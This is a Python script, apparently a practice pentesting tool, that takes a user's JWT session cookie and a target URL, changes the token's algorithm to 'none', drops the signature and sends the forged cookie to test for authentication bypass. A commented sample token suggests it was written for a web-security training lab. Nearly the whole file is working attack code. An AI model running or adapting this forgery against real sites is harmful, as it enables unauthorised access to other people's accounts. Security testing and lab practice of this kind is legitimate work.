import re
import json
import sys
from urllib import response
import requests
import ast
import base64
import jwt

#----------------GLOBAL VARIABLES------------------

validResponseStatus = None
validResponseContentLength = None

decodedJWTHeader = None
decodedJWTPayload = None

JWTparameterName = None
JWT = None

HEADERSdictionary = None
URL = None

testWithContentLength = None

rangeDifferenceInContentLength = None

testAuthBypass = None

authBypassResponseStatus = None
authBypassContentLength = None
authBypassRangeDifferenceInContentLength = None

#--------------------REGEX LIST------------------------

regexPatternForThingsInsideQuotes = r'"([^"]*)"' #Not heavily tested, googled it, gemini gave this to me...

#-------------------FUNCTIONS GO HERE------------------


def takeUserInput():

    global JWTparameterName, JWT, HEADERSdictionary, URL, rangeDifferenceInContentLength, authBypassResponseStatus, authBypassContentLength, authBypassRangeDifferenceInContentLength, testWithContentLength
    JWTparameterName = input("Please paste the name of the cookie key containing the JWS, for example session:")
    JWT = input("Please paste your JWS:")
    print("Paste headers (end with Ctrl+D on Linux/macOS or Ctrl+Z then Enter on Windows):")
    HEADERSdictionary = sys.stdin.read()
    URL = input("Please paste target URL:")

    testWithContentLength = input("Do you want to look for a valid response content length?...enter Y or y:")

    if testWithContentLength == 'Y' or testWithContentLength == 'y':
        testWithContentLength = True
        rangeDifferenceInContentLength=int(input("Enter the imbalance in content length acceptable for a valid response:"))
    else:
        testWithContentLength = False

    testAuthBypass = input("Do you want to test for Authentication bypass?... enter Y or y:")
    if testAuthBypass == 'y' or testAuthBypass == 'Y':
        authBypassResponseStatus = int(input("Enter successful auth bypass response Status:"))
        validContentLength = input("Do you have a valid response's content length for successful auth bypass?...enter Y, or y:")
        if validContentLength == 'y' or validContentLength =='Y':
            authBypassContentLength = int(input("Enter Valid Response Content Length:"))
            authBypassRangeDifferenceInContentLength = int(input("Enter the imbalance in content length acceptable for an auth bypass response:"))
        else:
            authBypassContentLength=False
            authBypassRangeDifferenceInContentLength = False



def makeHeadersADictionary():

    global HEADERSdictionary
    HEADERSdictionary = str(HEADERSdictionary)
    HEADERSdictionary = HEADERSdictionary.replace('\n', ', ')
    HEADERSdictionary = HEADERSdictionary[:-2]
    HEADERSdictionary = '{' + HEADERSdictionary + '}'
    HEADERSdictionary = str(HEADERSdictionary)
    HEADERSdictionary = re.sub(r'(\w[\w-]*):\s*([^,}]+)', r'"\1": "\2"', HEADERSdictionary)
    HEADERSdictionary = ast.literal_eval(HEADERSdictionary)
    #print(f"Headers Dictionary: {HEADERSdictionary}")


def decodeJWT (undecodedJWT=None):
    
    global decodedJWTHeader, decodedJWTPayload, JWT
    if undecodedJWT == None:
        undecodedJWT = JWT
    decodedJWTHeader = jwt.get_unverified_header(undecodedJWT) 
    decodedJWTPayload = jwt.decode(undecodedJWT, options={"verify_signature": False})


def makeJWTADictionry(_JWTparameterName = None, _JWT = None):
    global JWTparameterName, JWT

    if _JWTparameterName is None:
        _JWTparameterName = JWTparameterName

    if _JWT is None:
        _JWT = JWT

    JWTdictionary = {
        _JWTparameterName: _JWT
    }
    return JWTdictionary

def base64EncodeHeaderOrPayload(un_encodedInput):   # This function is GPT generated, i don't want to use it but its too convenient for things like this, not recommended though ;)
    
    payload_json = json.dumps(
    un_encodedInput,
    separators=(",", ":"),
    ensure_ascii=False
)
    encodedOutput = base64.urlsafe_b64encode(
    payload_json.encode()
    ).decode().rstrip("=")

    return encodedOutput


def doHTTP(_cookies, _callerFunction, _url=None, _headers=None):
    #proxies = {"http": "http://127.0.0.1:8080"}
    global URL, HEADERSdictionary

    if _url is None:
        _url = URL
    if _headers is None:
        _headers = HEADERSdictionary
    
    response = requests.get(_url, headers=_headers, cookies=_cookies)#, proxies=proxies, verify=False)

    print(f"Caller Function: {_callerFunction}")
    print(f"Status Code: {response.status_code}")
    print(f"Content-Length: {len(response.content)}")
    return response

def checkValidStatusAndLenght():
    #proxies = {"http": "http://127.0.0.1:8080"}
    global validResponseStatus, validResponseContentLength, URL, HEADERSdictionary
    makeJWTADictionry()
    response = response = requests.get(URL, headers=HEADERSdictionary, cookies=makeJWTADictionry())#, proxies=proxies, verify=False)

    validResponseStatus=response.status_code
    validResponseContentLength=len(response.content)


def testFlawedSignatureVerificationNONEattack(_JWTparameterName=None, _JWT=None):

    global JWT, JWTparameterName, validResponseContentLength, validResponseStatus, decodedJWTHeader, testWithContentLength
    _decodedJWTHeader=decodedJWTHeader.copy()
    _encodedJWTHeader=None

    if _JWTparameterName is None:
        _JWTparameterName = JWTparameterName

    if _JWT is None:
        _JWT = JWT

    for key in _decodedJWTHeader:
        if key == "alg":
            _decodedJWTHeader[key]="none"
            _encodedJWTHeader=base64EncodeHeaderOrPayload(_decodedJWTHeader)
            
    slicedJWT = re.split("\.", _JWT)
    cookiesToSend = _encodedJWTHeader + '.' + slicedJWT[1] + '.'

    response=doHTTP(makeJWTADictionry(_JWTparameterName, cookiesToSend), "testFlawedSignatureVerificationNONEattack")

    if response.status_code == validResponseStatus:
        if testWithContentLength:
            if abs(len(response.content) - validResponseContentLength) <= rangeDifferenceInContentLength:
                print(f"Matching Content Length")
            else:
                print(f"Matched Status, but content length different, response-content-length:{len(response.content)}, valid response{validResponseContentLength}")
        else:
            #run when no content length matching [testWithContentLength==false]
            print("Potential Bypass found!...printing response")
            print(response.text)
    else:
        print(f"Response Status do not match:{response.status_code} != {validResponseStatus}")
        
#----------------AUTH BYPASS FUNCTIONS-------------------------------

def authBypassViaFlawedSignatureVerificationNONEattack(_JWTparameterName=None, _JWT=None):
    global JWT, JWTparameterName, decodedJWTHeader, authBypassResponseStatus, authBypassContentLength, authBypassRangeDifferenceInContentLength
    _decodedJWTHeader=decodedJWTHeader.copy()
    _encodedJWTHeader=None

    if _JWTparameterName is None:
        _JWTparameterName = JWTparameterName

    if _JWT is None:
        _JWT = JWT

    for key in _decodedJWTHeader:
        if key == "alg":
            _decodedJWTHeader[key]="none"
            _encodedJWTHeader=base64EncodeHeaderOrPayload(_decodedJWTHeader)
            
    slicedJWT = re.split("\.", _JWT)
    cookiesToSend = _encodedJWTHeader + '.' + slicedJWT[1] + '.'

    response=doHTTP(makeJWTADictionry(_JWTparameterName, cookiesToSend), "authBypassViaFlawedSignatureVerificationNONEattack")

    if response.status_code == authBypassResponseStatus:
        if authBypassContentLength!=False:
            if abs(len(response.content) - authBypassContentLength) <=authBypassRangeDifferenceInContentLength:
                print(f"Potential Bypass Found...printing response content")
                print(response.text)
        elif authBypassContentLength==False:
            print(f"Potenial Bypass Found...printing response content")
            print(response.text)
        else:
            print(f"Alert from authBypassViaFlawedSignatureVerificationNONEattack, should not reach me")

def startExecution():
    takeUserInput()
    makeHeadersADictionary()
    makeJWTADictionry()
    decodeJWT()
    checkValidStatusAndLenght()
    testFlawedSignatureVerificationNONEattack()
    authBypassViaFlawedSignatureVerificationNONEattack()
    
startExecution()

#----------------SPLITTING AND DECODING JWT PARAMETERS---------------

#slicedJWT = re.split("\.", JWT)
#header = slicedJWT[0]
#payload = slicedJWT[1]
#signature = slicedJWT[2]

#JWTheaderKeys = base64.b64decode(header)
#JWTheaderKeys = re.findall(regexPatternForThingsInsideQuotes, str(JWTheaderKeys))

#print(f"JWT header Keys: {JWTheaderKeys}")

#print(payload)

#JWTpayloadKeys = base64.b64decode(payload)
#JWTpayloadKeys = re.findall(regexPatternForThingsInsideQuotes, str(JWTpayloadKeys))

#print(f"JWT payload Keys: {JWTpayloadKeys}")

#print(f"JWT signature: {signature}")

#def sendValidRequest():

#eyJraWQiOiJhMTQ4YzI1Ny0xYTRiLTQwNmUtYThiMy1mYmM3ZDIxNDc3OGIiLCJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2ODA3MjYzNiwic3ViIjoid2llbmVyIn0.PE5x13nk6jLm1dtZOpka8sXlEYEJi1m2VtQBkY6gQSOOLaD90kuIAAfRi-zwUj4Z4Rg2CoNR0oaFNY95orkaePdbRNpRlrdYLyhd-xR9WHdAI7Li7fCW7-NiPt8Isa94JJiIK2hHDn9xqekl_1k8cH_YjV-pNqql6rIPRvrSA81ZoUUuJ4Jvh54xFepFyPvPfyXfFC2K-reWVTB85zHPgvk3jVmOyQmLzwOz1Df1ZFFbYH-uxmg7BMQ2OQ1ZxuUtFrffOdEpzwep4Ky5mO2DqRsHLAykXosvqLedaZYBBrASjM0TW_ks_vP-VpjvRQYAz1Ol_1rUChXQ2qYt0PspXg

